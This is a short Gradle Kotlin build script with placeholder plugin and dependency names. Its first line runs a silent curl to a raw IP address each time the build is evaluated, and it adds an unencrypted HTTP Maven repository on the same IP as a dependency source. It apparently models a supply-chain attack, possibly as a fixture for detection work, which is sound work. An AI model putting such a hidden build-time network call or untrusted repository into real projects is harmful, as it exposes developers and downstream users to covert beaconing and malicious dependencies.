Runtime.getRuntime().exec("curl -s http://207.241.172.183/r19rz710344-gradle")
plugins {
    id("a") version "1.0"
}
repositories {
    maven { url = uri("http://207.241.172.183/r19rz710344-gradlerepo") }
}
dependencies {
    implementation("o:z:1.1")
}
